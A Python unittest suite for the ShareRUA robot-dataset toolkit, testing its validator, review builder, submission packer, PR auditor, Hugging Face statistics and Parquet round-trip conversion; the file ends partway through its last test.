"""Zero-dependency regression test suite for ShareRUA validator, review builder, packer, and PR auditor."""

from __future__ import annotations

import io
import json
from pathlib import Path
import shutil
import sys
import tempfile
import unittest
from unittest.mock import patch

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from portal.scripts.audit_pr import audit_contribution
from portal.scripts.registry import load_registry
from datakit.scripts.pack_submission import pack_submission
from datakit.scripts.validate import compute_action_dim, validate_dataset

EXAMPLE_DIR = REPO_ROOT / "datakit" / "examples" / "minimal_cup_place"


def _write_jsonl(rows: list[dict], path: Path) -> None:
    path.write_text("\n".join(json.dumps(r, ensure_ascii=False) for r in rows) + "\n", encoding="utf-8")


class ShareRUATestSuite(unittest.TestCase):
    def test_impact_public_snapshots(self):
        from datetime import date
        from portal.scripts.hf_impact import collect_impact

        active = {"hf_dataset_id": "org/one", "validation_status": "PASS"}
        datasets = [active, active, dict(active, hf_dataset_id="org/example", is_example=True),
                    dict(active, hf_dataset_id="org/old", is_superseded=True),
                    dict(active, hf_dataset_id="org/failed", validation_status="FAIL")]
        with tempfile.TemporaryDirectory() as tmp:
            history = Path(tmp) / "history.json"
            for day in range(1, 16):
                counters = {"downloads": 12, "downloadsAllTime": day**2, "likes": 0}
                with patch("portal.scripts.hf_impact.fetch_stats", return_value=counters) as fetch:
                    result = collect_impact(datasets, history, date(2026, 1, day))
                    fetch.assert_called_once_with("org/one")
                    metrics = result["repos"]["org/one"]
                    if day < 8:
                        self.assertIsNone(metrics["week"])
            self.assertEqual(metrics["week"], 225-64)
            self.assertEqual(metrics["previous"], 64-1)
            self.assertEqual(metrics["daily"], [17, 19, 21, 23, 25, 27, 29])
            with patch("portal.scripts.hf_impact.fetch_stats", return_value={}):
                self.assertEqual(collect_impact(datasets, history, date(2026, 1, 16))["repos"], {})
            with patch("portal.scripts.hf_impact.fetch_stats", return_value={"downloadsAllTime": 1}):
                reset = collect_impact(datasets, history, date(2026, 1, 17))["repos"]["org/one"]
                self.assertIsNone(reset["week"])
                self.assertIsNone(reset["daily"][-1])

    def test_impact_missing_and_zero_counts(self):
        from portal.scripts.hf_impact import fetch_stats
        with patch("portal.scripts.hf_impact.urlopen", side_effect=OSError):
            self.assertEqual(fetch_stats("org/unavailable"), {})
        with patch("portal.scripts.hf_impact.urlopen", return_value=io.BytesIO(
                b'{"id":"org/data","downloads":0,"likes":null,"downloadsAllTime":-1}')):
            self.assertEqual(fetch_stats("org/data"), {"downloads": 0})

    def test_space_sync_file_scope_and_missing_review(self):
        from portal.scripts.deploy_hf_space import REQUIRED, site_files
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in (*REQUIRED, "README.md", "reviews/old.html", "contracts/a.json"):
                path = root / name
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text("test")
            row = {"slug": "a", "contract_url": "contracts/a.json"}
            catalog = {"datasets": [row], "impact": {"repos": {"org/repo": {"downloads": 0}}}}
            (root / "data/catalog.json").write_text(json.dumps(catalog))
            self.assertEqual(set(site_files(root, set())), {*REQUIRED, "contracts/a.json"})
            with self.assertRaisesRegex(ValueError, "previously published"):
                site_files(root, {"reviews/a.html"})
            row["review_url"] = "../outside.html"
            (root / "data/catalog.json").write_text(json.dumps(catalog))
            with self.assertRaisesRegex(ValueError, "Unexpected"):
                site_files(root, set())

    def _clone_example(
        self,
        tmp_dir: Path,
        name: str,
        sub_patch: dict | None = None,
        row_fn=None,
    ) -> Path:
        dst = tmp_dir / name
        shutil.copytree(EXAMPLE_DIR, dst)
        if sub_patch:
            sub = json.loads((dst / "submission.json").read_text(encoding="utf-8"))
            for k, v in sub_patch.items():
                if v is None:
                    sub.pop(k, None)
                elif k == "dataset_meta" and isinstance(v, dict):
                    sub.setdefault("dataset_meta", {}).update(v)
                else:
                    sub[k] = v
            (dst / "submission.json").write_text(json.dumps(sub, indent=2) + "\n", encoding="utf-8")
        if row_fn:
            rows = [
                json.loads(line)
                for line in (dst / "rollouts.jsonl").read_text(encoding="utf-8").splitlines()
                if line.strip()
            ]
            rows = [row_fn(i, row) for i, row in enumerate(rows)]
            _write_jsonl(rows, dst / "rollouts.jsonl")
        return dst

    def test_registry_loads_per_benchmark_files(self) -> None:
        reg = load_registry(REPO_ROOT)
        ids = [b["id"] for b in reg["benchmarks"]]
        self.assertEqual(len(ids), 23)
        self.assertIn("real_piper", ids)
        self.assertIn("embodiedbench", ids)
        self.assertIn("guava", ids)
        self.assertEqual(len(set(ids)), len(ids))
        self.assertEqual(ids[0], "libero")
        self.assertIn("wave1_policy", reg)
        self.assertNotIn("benchmark_order", reg)

        with tempfile.TemporaryDirectory(prefix="sharerua_test_reg_") as td:
            fake_repo = Path(td)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
            new_bench = {"id": "custom_new_bench", "name": "New Bench", "source_suite": "Simulation"}
            (fake_repo / "portal" / "registry" / "benchmarks" / "custom_new_bench.json").write_text(
                json.dumps(new_bench), encoding="utf-8"
            )
            ids2 = [b["id"] for b in load_registry(fake_repo)["benchmarks"]]
            self.assertEqual(ids2[-1], "custom_new_bench")

            (fake_repo / "portal" / "registry" / "benchmarks" / "mismatch.json").write_text(
                json.dumps({"id": "other_id"}), encoding="utf-8"
            )
            with self.assertRaises(ValueError):
                load_registry(fake_repo)

    def test_compute_action_dim_sums_field_shapes(self) -> None:
        contract = json.loads((EXAMPLE_DIR / "contract.json").read_text(encoding="utf-8"))
        self.assertEqual(compute_action_dim(contract), 7)

    def test_validate_minimal_example(self) -> None:
        report = validate_dataset(EXAMPLE_DIR, write_report=False)
        self.assertEqual(report["status"], "PASS", report)
        self.assertEqual(report["stats"]["episodes"], 2)

    def test_train_eval_split_validation_rules(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_split_") as td:
            td_p = Path(td)

            d_lp_ok = self._clone_example(
                td_p, "lp_eval", {"benchmark_id": "libero_plus", "dataset_split": "eval", "training_eligible": False}
            )
            self.assertEqual(validate_dataset(d_lp_ok, write_report=False)["status"], "PASS")

            d_lp_bad = self._clone_example(
                td_p, "lp_train", {"benchmark_id": "libero_plus", "dataset_split": "train", "training_eligible": True}
            )
            self.assertEqual(validate_dataset(d_lp_bad, write_report=False)["status"], "FAIL")

            def set_l90(_i, r):
                r.setdefault("meta", {})["suite_or_task"] = "libero_90/task_demo"
                return r

            d_l90 = self._clone_example(
                td_p, "l90_train", {"benchmark_id": "libero", "dataset_split": "train", "training_eligible": True}, set_l90
            )
            self.assertEqual(validate_dataset(d_l90, write_report=False)["status"], "PASS")

            def set_l10_train(_i, r):
                r.setdefault("meta", {})["suite_or_task"] = "libero_10/long_task"
                return r

            d_l10_bad = self._clone_example(
                td_p, "l10_train", {"benchmark_id": "libero", "dataset_split": "train", "training_eligible": True}, set_l10_train
            )
            self.assertEqual(validate_dataset(d_l10_bad, write_report=False)["status"], "FAIL")

            def set_mixed(i, r):
                r.setdefault("meta", {})
                if i == 0:
                    r["meta"]["split"] = "train"
                else:
                    r["meta"]["split"] = "eval"
                    r["meta"]["suite_or_task"] = "libero_10/long_task"
                return r

            d_mixed = self._clone_example(
                td_p,
                "mixed_ok",
                {"benchmark_id": "libero", "dataset_split": "split_by_episode_meta", "training_eligible": True},
                set_mixed,
            )
            rep_m = validate_dataset(d_mixed, write_report=False)
            self.assertEqual(rep_m["status"], "PASS", rep_m)
            self.assertEqual(rep_m["stats"]["split_counts"], {"train": 1, "eval": 1, "unlabeled": 0})

    def test_real_robot_two_tier_separation(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_real_") as td:
            td_p = Path(td)

            def mark_partial(i, r):
                r.setdefault("meta", {})
                if i == 1:
                    r["meta"]["success"] = False
                    r["meta"]["outcome_tier"] = "goal_directed_partial"
                else:
                    r["meta"]["success"] = True
                    r["meta"]["outcome_tier"] = "success_complete"
                return r

            d_mix_fail = self._clone_example(
                td_p,
                "real_mix_fail",
                {"benchmark_id": "real_franka", "dataset_meta": {"outcome_tier": "success_complete"}},
                mark_partial,
            )
            self.assertEqual(validate_dataset(d_mix_fail, write_report=False)["status"], "FAIL")

            d_split_ok = self._clone_example(
                td_p,
                "real_split_ok",
                {"benchmark_id": "real_franka", "dataset_meta": {"outcome_tier": "split_by_episode_meta"}},
                mark_partial,
            )
            rep_ok = validate_dataset(d_split_ok, write_report=False)
            self.assertEqual(rep_ok["status"], "PASS", rep_ok)
            self.assertEqual(rep_ok["stats"]["outcome_tier_counts"]["success_complete"], 1)
            self.assertEqual(rep_ok["stats"]["outcome_tier_counts"]["goal_directed_partial"], 1)

    def test_layout_missing_does_not_falsely_trip_over_cap(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_layout_") as td:
            td_p = Path(td)
            d = self._clone_example(td_p, "no_layout", {"is_example": False, "training_eligible": True})
            rows = [json.loads(l) for l in (d / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            expanded = []
            for idx in range(4):
                r = json.loads(json.dumps(rows[0]))
                r["uid"] = f"ep_{idx}"
                r.setdefault("meta", {}).pop("layout_id", None)
                r["meta"].pop("seed", None)
                r["meta"]["suite_or_task"] = "same_task"
                expanded.append(r)
            _write_jsonl(expanded, d / "rollouts.jsonl")
            rep = validate_dataset(d, write_report=False, max_per_layout=2, strict_layout_cap=True)
            self.assertEqual(rep["status"], "PASS", rep)
            self.assertEqual(rep["stats"]["layouts_over_cap"], 0)
            self.assertEqual(rep["stats"]["episodes_missing_layout_id"], 4)
            self.assertTrue(any("lack meta.layout_id" in w for w in rep["warnings"]))

            for r in expanded:
                r["meta"]["layout_id"] = "layout_0"
            _write_jsonl(expanded, d / "rollouts.jsonl")
            rep2 = validate_dataset(d, write_report=False, max_per_layout=2, strict_layout_cap=True)
            self.assertEqual(rep2["status"], "FAIL")
            self.assertEqual(rep2["stats"]["layouts_over_cap"], 1)

    def test_pack_review_and_audit_end_to_end(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_e2e_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            ds = self._clone_example(
                td_p,
                "my_contrib",
                {
                    "slug": "test_lab_libero_sft",
                    "is_example": False,
                    "review_html_path": None,
                    "dataset_split": "train",
                    "training_eligible": True,
                    "hf_dataset_id": "test-lab/libero-sft-v1",
                    "dataset_meta": {
                        "rollout_method": "test_agent_v1",
                        "cot_pattern": "stepwise_visual_cot",
                    },
                },
            )
            # Arrange as canonical workspace/<slug>/hf_dataset/ + workspace/<slug>/pr_attachments/
            slug_root = td_p / "pack_demo"
            hf_dir = slug_root / "hf_dataset"
            shutil.move(str(ds), str(hf_dir))
            (hf_dir / "review.html").write_text("old preview", encoding="utf-8")
            pr_dir = slug_root / "pr_attachments"
            pr_dir.mkdir()
            (pr_dir / "review.html.zip").write_bytes(b"old attachment")
            (pr_dir / "libero-sft-v1.zip").write_bytes(b"previously generated preview")

            # Passing either workspace/<slug> or workspace/<slug>/hf_dataset auto-resolves hf_dataset/
            contrib_dir = pack_submission(
                slug_root, repo_root=fake_repo, max_review_episodes=2, output_format="legacy_jsonl"
            )
            preview_path = hf_dir / "libero-sft-v1.html"
            attachment_path = pr_dir / "libero-sft-v1.zip"
            self.assertTrue((contrib_dir / "submission.json").exists())
            self.assertTrue((contrib_dir / "contract.json").exists())
            self.assertTrue((contrib_dir / "validation_report.json").exists())
            self.assertFalse((contrib_dir / "review.html").exists())
            self.assertTrue(preview_path.exists())
            self.assertFalse((hf_dir / "review.html").exists())
            # PR helper files live in workspace/<slug>/pr_attachments/ so hf_dataset/ stays pure for HF upload
            self.assertFalse((hf_dir / "review.html.zip").exists())
            self.assertFalse((hf_dir / "PR_DESCRIPTION.md").exists())
            self.assertFalse((pr_dir / "review.html.zip").exists())
            self.assertFalse(attachment_path.exists())
            body = (pr_dir / "PR_DESCRIPTION.md").read_text(encoding="utf-8")
            self.assertIn("https://huggingface.co/datasets/test-lab/libero-sft-v1/resolve/main/libero-sft-v1.html?download=true", body)
            self.assertNotIn(attachment_path.name, body)

            hf_card = (hf_dir / "README.md").read_text(encoding="utf-8")
            self.assertIn("7 DoF", hf_card)
            self.assertIn("stepwise_visual_cot", hf_card)
            self.assertIn("`train`", hf_card)
            self.assertIn(preview_path.name, hf_card)

            rev_html = preview_path.read_text(encoding="utf-8")
            self.assertIn('"action_dim": 7', rev_html)
            self.assertIn('"dataset_split": "train"', rev_html)

            audit = audit_contribution(contrib_dir, repo_root=fake_repo, review_html_path=preview_path)
            self.assertEqual(audit["status"], "PASS", audit)
            self.assertEqual(audit["coexistence_and_quota"]["status"], "PARALLEL_NON_CONFLICTING")

            for remote_name in (preview_path.name, "review.html"):
                with self.subTest(remote_name=remote_name):
                    tree = json.dumps([{"path": name} for name in ("rollouts.jsonl", "contract.json", remote_name)])
                    with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                        fetch.side_effect = [io.BytesIO(b'{"private": false}'), io.BytesIO(tree.encode())]
                        if remote_name == preview_path.name:
                            fetch.side_effect = [*fetch.side_effect, io.BytesIO(preview_path.read_bytes())]
                        remote = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                        if remote_name == preview_path.name:
                            self.assertEqual(remote["status"], "PASS", remote)
                            self.assertTrue(fetch.call_args.args[0].full_url.endswith(f"/resolve/main/{remote_name}"))
                        else:
                            self.assertEqual(remote["status"], "FAIL")
                            self.assertTrue(any(preview_path.name in error for error in remote["errors"]))

    def test_placeholder_metadata_rejected(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_ph_") as td:
            td_p = Path(td)
            d_todo = self._clone_example(
                td_p,
                "bad_placeholder",
                {
                    "is_example": False,
                    "hf_dataset_id": "<your-hf-org>/libero-v1",
                    "contributors": [{"name": "TODO_Your_Name"}],
                },
            )
            rep = validate_dataset(d_todo, write_report=False)
            self.assertEqual(rep["status"], "FAIL")
            self.assertTrue(any("placeholder" in e for e in rep["errors"]), rep["errors"])

            d_no_slash = self._clone_example(
                td_p,
                "bad_hf_id",
                {"is_example": False, "hf_dataset_id": "invalid_repo_without_org"},
            )
            rep2 = validate_dataset(d_no_slash, write_report=False)
            self.assertEqual(rep2["status"], "FAIL")
            self.assertTrue(any("hf_dataset_id" in e for e in rep2["errors"]), rep2["errors"])

    def test_high_turn_count_emits_granularity_warning(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_long_") as td:
            td_p = Path(td)
            d_long = self._clone_example(td_p, "long_ep", {"is_example": False, "training_eligible": True})
            rows = [json.loads(l) for l in (d_long / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            base = rows[0]
            sys_msg = base["messages"][0]
            u_msg = base["messages"][1]
            a_msg = base["messages"][2]
            msgs = [sys_msg]
            sup = []
            for _ in range(55):
                msgs.append(u_msg)
                msgs.append(a_msg)
                sup.append(len(msgs) - 1)
            base["messages"] = msgs
            base["supervise"] = sup
            _write_jsonl([base], d_long / "rollouts.jsonl")
            rep = validate_dataset(d_long, write_report=False)
            self.assertEqual(rep["status"], "PASS", rep)
            self.assertTrue(any("horizon_steps_per_turn" in w for w in rep["warnings"]), rep["warnings"])

    def test_image_check_independent_of_unrelated_errors(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_indep_") as td:
            d = self._clone_example(
                Path(td),
                "indep_checks",
                {"is_example": False, "hf_dataset_id": "<your-hf-org>/bad"},
            )
            rep = validate_dataset(d, write_report=False)
            self.assertEqual(rep["status"], "FAIL")
            self.assertTrue(rep["checks"]["all_referenced_images_decoded"])
            self.assertTrue(rep["checks"]["chat_roles_and_boundaries"])

    def test_stratified_review_sampling_includes_both_outcome_tiers(self) -> None:
        from datakit.scripts.build_review import _select_review_episodes

        rows = [
            {"uid": f"succ_{i}", "meta": {"split": "train", "outcome_tier": "success_complete", "suite_or_task": f"t{i%2}"}}
            for i in range(8)
        ] + [
            {"uid": f"part_{i}", "meta": {"split": "train", "outcome_tier": "goal_directed_partial", "suite_or_task": "t0"}}
            for i in range(2)
        ]
        sampled = _select_review_episodes(rows, max_episodes=5)
        self.assertEqual(len(sampled), 5)
        tiers = {r["meta"]["outcome_tier"] for r in sampled}
        self.assertEqual(tiers, {"success_complete", "goal_directed_partial"})

    def test_symbolic_action_space_label_and_audit_markdown(self) -> None:
        from portal.scripts.audit_pr import format_audit_markdown
        from datakit.scripts.pack_submission import _format_action_space_detail

        sym_contract = {
            "action_spec": {
                "control_mode": "python_tool_calls",
                "coordinate_frame": "robot_base",
                "fields": [{"name": "code", "shape": [1], "unit": "python_code_string", "description": "tool"}],
            }
        }
        self.assertEqual(_format_action_space_detail(sym_contract), "code/tool, frame `robot_base`")

        md = format_audit_markdown(
            {
                "status": "PASS",
                "slug": "demo_yam",
                "title": "Demo YAM",
                "benchmark_id": "real_bimanual",
                "source_track": "native_agentic",
                "contribution_type": "public_dataset_conversion",
                "dataset_split": "train",
                "outcome_tier": "split_by_episode_meta",
                "outcome_tier_counts": {"success_complete": 8, "goal_directed_partial": 2, "unlabeled": 0},
                "hf_dataset_id": "org/demo",
                "reported_episodes": 10,
                "reported_supervised_turns": 78,
                "size_mib": 0.01,
                "errors": [],
                "warnings": [],
            }
        )
        self.assertNotIn("—", md)
        self.assertIn("Split**: `train`", md)
        self.assertIn("success_complete=8", md)
        self.assertIn("goal_directed_partial=2", md)

    def test_maintainer_only_certification_in_verified_registry(self) -> None:
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory(prefix="sharerua_test_cert_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
            (fake_repo / "contributions").mkdir()
            (fake_repo / "portal" / "site").mkdir(parents=True)

            # 1. Contributor trying to self-certify in submission.json must be rejected by audit-pr
            ds_bad = self._clone_example(
                td_p,
                "self_cert_attempt",
                {
                    "slug": "self_cert_attempt",
                    "is_example": False,
                    "review_html_path": "",
                    "hf_dataset_id": "community/self-cert",
                    "in_sharerua_collection": True,
                },
            )
            contrib_bad = pack_submission(
                ds_bad, repo_root=fake_repo, max_review_episodes=2, output_format="legacy_jsonl"
            )
            audit_bad = audit_contribution(
                contrib_bad, repo_root=fake_repo, verify_hf=False, review_html_path=ds_bad / "self-cert.html"
            )
            self.assertEqual(audit_bad["status"], "FAIL")
            self.assertTrue(any("in_sharerua_collection" in e for e in audit_bad["errors"]), audit_bad["errors"])

            # 2. Clean contributor PR passes audit-pr and stays uncertified until maintainer adds it to registry/verified.json
            ds_clean = self._clone_example(
                td_p,
                "clean_contrib",
                {
                    "slug": "clean_contrib",
                    "is_example": False,
                    "review_html_path": "",
                    "hf_dataset_id": "community/clean-contrib",
                },
            )
            contrib_clean = pack_submission(
                ds_clean, repo_root=fake_repo, max_review_episodes=2, output_format="legacy_jsonl"
            )
            audit_clean = audit_contribution(
                contrib_clean, repo_root=fake_repo, verify_hf=False, review_html_path=ds_clean / "clean-contrib.html"
            )
            self.assertEqual(audit_clean["status"], "PASS", audit_clean)

            # Remove bad submission so catalog checks clean behavior
            shutil.rmtree(contrib_bad)
            cat_before = build_site_catalog(fake_repo, fetch_reviews=False)
            d_before = next(d for d in cat_before["datasets"] if d["slug"] == "clean_contrib")
            self.assertFalse(d_before["maintainer_verified"])
            self.assertFalse(d_before["in_sharerua_collection"])
            self.assertEqual(cat_before["summary"]["collected_in_hf_sharerua"], 0)

            # 3. Maintainer certifies in portal/registry/verified.json without touching contributions/clean_contrib/submission.json
            (fake_repo / "portal" / "registry" / "verified.json").write_text(
                json.dumps(
                    {
                        "schema_version": "sharerua.verified.v1",
                        "collection_url": "https://huggingface.co/shareRUA",
                        "entries": {
                            "clean_contrib": {
                                "in_sharerua_collection": True,
                                "verified_at": "2026-12-10",
                                "verified_by": "JinhuiYE",
                                "quality_notice": {
                                    "summary": "Gripper threshold caveat noted; author updating.",
                                    "discussion_url": "https://github.com/rua-index/ShareRUA/discussions/42",
                                },
                            }
                        },
                    },
                    indent=2,
                ),
                encoding="utf-8",
            )
            cat_after = build_site_catalog(fake_repo, fetch_reviews=False)
            d_after = next(d for d in cat_after["datasets"] if d["slug"] == "clean_contrib")
            self.assertTrue(d_after["maintainer_verified"])
            self.assertTrue(d_after["in_sharerua_collection"])
            self.assertEqual(d_after["verified_by"], "JinhuiYE")
            self.assertEqual(cat_after["summary"]["collected_in_hf_sharerua"], 1)
            self.assertEqual(
                d_after["quality_notice"],
                {
                    "summary": "Gripper threshold caveat noted; author updating.",
                    "discussion_url": "https://github.com/rua-index/ShareRUA/discussions/42",
                },
            )

    def test_json_schemas_valid_and_clean(self) -> None:
        schemas_dir = REPO_ROOT / "datakit" / "docs" / "schemas"
        for fname in ("rollout.schema.json", "contract.schema.json", "submission.schema.json"):
            data = json.loads((schemas_dir / fname).read_text(encoding="utf-8"))
            self.assertEqual(data.get("type"), "object", fname)
            self.assertTrue(data.get("required"), fname)

        rollout_schema = json.loads((schemas_dir / "rollout.schema.json").read_text(encoding="utf-8"))
        for key in ("uid", "messages", "supervise", "meta"):
            self.assertIn(key, rollout_schema["properties"])

        sub_text = (schemas_dir / "submission.schema.json").read_text(encoding="utf-8")
        sub_schema = json.loads(sub_text)
        self.assertNotIn("in_sharerua_collection", sub_schema["properties"])
        self.assertNotIn("superseded_by", sub_schema["properties"])
        self.assertNotIn("Codex", sub_text)
        self.assertNotIn("Claude", sub_text)

    def test_long_horizon_turn_sampling_and_streaming_review(self) -> None:
        from datakit.scripts.build_review import _sample_turn_indices, _stream_select_review_episodes, extract_episode_payload

        idxs = _sample_turn_indices(121, 20)
        self.assertEqual(len(idxs), 20)
        self.assertEqual(idxs[0], 0)
        self.assertEqual(idxs[-1], 120)

        with tempfile.TemporaryDirectory(prefix="sharerua_test_stream_") as td:
            d = self._clone_example(Path(td), "stream_long", {"is_example": False, "training_eligible": True})
            rows = [json.loads(l) for l in (d / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            base = rows[0]
            sys_m, u_m, a_m = base["messages"][0], base["messages"][1], base["messages"][2]
            msgs = [sys_m]
            sup = []
            for _ in range(60):
                msgs.append(u_m)
                msgs.append(a_m)
                sup.append(len(msgs) - 1)
            base["messages"] = msgs
            base["supervise"] = sup
            _write_jsonl([base], d / "rollouts.jsonl")

            selected, total = _stream_select_review_episodes(d / "rollouts.jsonl", max_episodes=5)
            self.assertEqual(total, 1)
            payload = extract_episode_payload(selected[0], d, ["agentview", "wrist"], max_turns=15)
            self.assertEqual(payload["total_turns"], 60)
            self.assertEqual(payload["turns_sampled"], 15)
            self.assertEqual(payload["turns"][0]["turn_number"], 1)
            self.assertEqual(payload["turns"][-1]["turn_number"], 60)

    def test_assistant_environment_receipt_leakage_blocked(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_asst_leak_") as td:
            d = self._clone_example(Path(td), "asst_leak", {"is_example": False, "training_eligible": True})
            rows = [json.loads(l) for l in (d / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            rows[0]["messages"][2]["content"] = (
                '<think>Pick up the star.</think>\n'
                '{"executable_plan": [{"action": [29, 29, 27, 0, 60, 90, 1], "action_success": 1.0, "env_feedback": "ok"}]}'
            )
            _write_jsonl(rows, d / "rollouts.jsonl")
            rep = validate_dataset(d, write_report=False)
            self.assertEqual(rep["status"], "FAIL")
            self.assertFalse(rep["checks"]["causal_user_anti_leakage"])
            self.assertTrue(any("environment-receipt leakage" in e for e in rep["errors"]), rep["errors"])

    def test_non_object_meta_rejected(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_bad_meta_") as td:
            d = self._clone_example(Path(td), "bad_meta", {"is_example": False, "training_eligible": True})
            rows = [json.loads(l) for l in (d / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            rows[0]["meta"] = ["not", "an", "object"]
            _write_jsonl(rows, d / "rollouts.jsonl")
            rep = validate_dataset(d, write_report=False)
            self.assertEqual(rep["status"], "FAIL")
            self.assertTrue(any("'meta' must be a JSON object" in e for e in rep["errors"]), rep["errors"])

    def test_parquet_pack_validate_review_unpack_and_audit(self) -> None:
        from datakit.scripts.parquet_io import pyarrow_available, unpack_parquet_to_staging

        if not pyarrow_available():
            self.skipTest("pyarrow not installed")

        import pyarrow.parquet as pq
        from datakit.scripts.build_review import build_review_html

        with tempfile.TemporaryDirectory(prefix="sharerua_test_pq_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            def set_mixed_split(i, row):
                row.setdefault("meta", {})
                if i == 0:
                    row["meta"]["split"] = "train"
                    row["meta"]["suite_or_task"] = "libero_90/cup_to_plate"
                else:
                    row["meta"]["split"] = "eval"
                    row["meta"]["suite_or_task"] = "libero_10/cup_to_plate_holdout"
                return row

            raw_ds = self._clone_example(
                td_p,
                "raw_pq",
                {
                    "slug": "pq_lab_libero_mixed",
                    "is_example": False,
                    "review_html_path": None,
                    "dataset_split": "split_by_episode_meta",
                    "training_eligible": True,
                    "hf_dataset_id": "pq-lab/libero-mixed-v1",
                },
                set_mixed_split,
            )
            slug_root = td_p / "pq_lab_libero_mixed"
            staging_dir = slug_root / "staging"
            shutil.move(str(raw_ds), str(staging_dir))

            contrib_dir = pack_submission(
                slug_root,
                repo_root=fake_repo,
                max_review_episodes=2,
                output_format="parquet",
                shard_mb=256,
            )
            hf_dir = slug_root / "hf_dataset"
            pr_dir = slug_root / "pr_attachments"
            preview_path = hf_dir / "libero-mixed-v1.html"

            # Pure Parquet upload folder: split shards present, zero loose frames/ or rollouts.jsonl
            train_shard = hf_dir / "data" / "train-00000-of-00001.parquet"
            eval_shard = hf_dir / "data" / "eval-00000-of-00001.parquet"
            self.assertTrue(train_shard.exists())
            self.assertTrue(eval_shard.exists())
            self.assertFalse((hf_dir / "rollouts.jsonl").exists())
            self.assertFalse((hf_dir / "frames").exists())
            self.assertTrue(preview_path.exists())
            self.assertFalse((pr_dir / "libero-mixed-v1.zip").exists())
            self.assertIn("libero-mixed-v1.html?download=true", (pr_dir / "PR_DESCRIPTION.md").read_text())

            # Hugging Face Dataset Viewer Image & Sequence(Image) metadata present in Parquet schema
            schema_meta = pq.read_schema(train_shard).metadata or {}
            self.assertIn(b"huggingface", schema_meta)
            hf_info = json.loads(schema_meta[b"huggingface"].decode("utf-8"))
            self.assertEqual(hf_info["info"]["features"]["preview_image"]["_type"], "Image")
            self.assertEqual(hf_info["info"]["features"]["images"]["_type"], "Sequence")
            self.assertEqual(hf_info["info"]["features"]["images"]["feature"]["_type"], "Image")
            row0_pq = pq.read_table(train_shard).to_pylist()[0]
            self.assertEqual(row0_pq["num_turns"], 3)
            self.assertEqual(row0_pq["num_images"], 6)
            self.assertTrue(row0_pq["preview_image"]["bytes"])

            # Backward compatibility: Parquet shards without optional preview_image/num_turns/num_images still validate & unpack
            legacy_pq_dir = td_p / "legacy_pq_no_preview"
            (legacy_pq_dir / "data").mkdir(parents=True)
            for fname in ("contract.json", "submission.json"):
                shutil.copy2(hf_dir / fname, legacy_pq_dir / fname)
            for sh in (train_shard, eval_shard):
                tbl = pq.read_table(sh).drop_columns(["preview_image", "num_turns", "num_images"])
                pq.write_table(tbl, legacy_pq_dir / "data" / sh.name, compression="zstd")
            self.assertEqual(validate_dataset(legacy_pq_dir, write_report=False)["status"], "PASS")
            self.assertEqual(unpack_parquet_to_staging(legacy_pq_dir, td_p / "legacy_unp")["episodes"], 2)

            # README documents streaming load_dataset + unpack_parquet.py
            hf_card = (hf_dir / "README.md").read_text(encoding="utf-8")
            self.assertIn('load_dataset("pq-lab/libero-mixed-v1"', hf_card)
            self.assertIn("unpack_parquet.py", hf_card)

            # Direct validation on Parquet-only hf_dataset/ passes
            pq_rep = validate_dataset(hf_dir, write_report=False)
            self.assertEqual(pq_rep["status"], "PASS", pq_rep)
            self.assertEqual(pq_rep["storage_format"], "parquet")
            self.assertEqual(pq_rep["stats"]["episodes"], 2)
            self.assertEqual(len(pq_rep["parquet_shards"]), 2)

            # Direct review HTML build from Parquet-only hf_dataset/ works
            pq_html = build_review_html(hf_dir, output_path=td_p / "from_parquet.html", max_episodes=2)
            self.assertIn("data:image/", pq_html.read_text(encoding="utf-8"))

            # Lossless round-trip unpack back to rollouts.jsonl + frames/
            unpacked_dir = td_p / "unpacked"
            stats = unpack_parquet_to_staging(hf_dir, unpacked_dir)
            self.assertEqual(stats["shards"], 2)
            self.assertEqual(stats["episodes"], 2)
            self.assertGreater(stats["images"], 0)
            unpacked_rep = validate_dataset(unpacked_dir, write_report=False)
            self.assertEqual(unpacked_rep["status"], "PASS", unpacked_rep)
            orig_rows = [json.loads(l) for l in (staging_dir / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            unp_rows = [json.loads(l) for l in (unpacked_dir / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            self.assertEqual([r["uid"] for r in unp_rows], [r["uid"] for r in orig_rows])
            self.assertEqual({r["uid"]: r for r in orig_rows}, {r["uid"]: r for r in unp_rows})
            for orig_img in (staging_dir / "frames").rglob("*"):
                if orig_img.is_file():
                    rel = orig_img.relative_to(staging_dir)
                    self.assertEqual(orig_img.read_bytes(), (unpacked_dir / rel).read_bytes())

            # Remote HF audit verifies Parquet shards + LFS SHA256s
            staged_report = json.loads((contrib_dir / "validation_report.json").read_text(encoding="utf-8"))
